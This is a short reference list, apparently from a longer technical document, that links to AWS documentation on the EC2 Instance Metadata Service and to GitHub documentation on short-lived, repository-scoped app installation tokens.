- **AWS EC2 Documentation — Use the Instance Metadata Service (IMDS / `169.254.169.254`)**: [docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- **GitHub Documentation — Authenticating as a GitHub App Installation** (1-hour expiring, repository-scoped installation access tokens): [docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation)
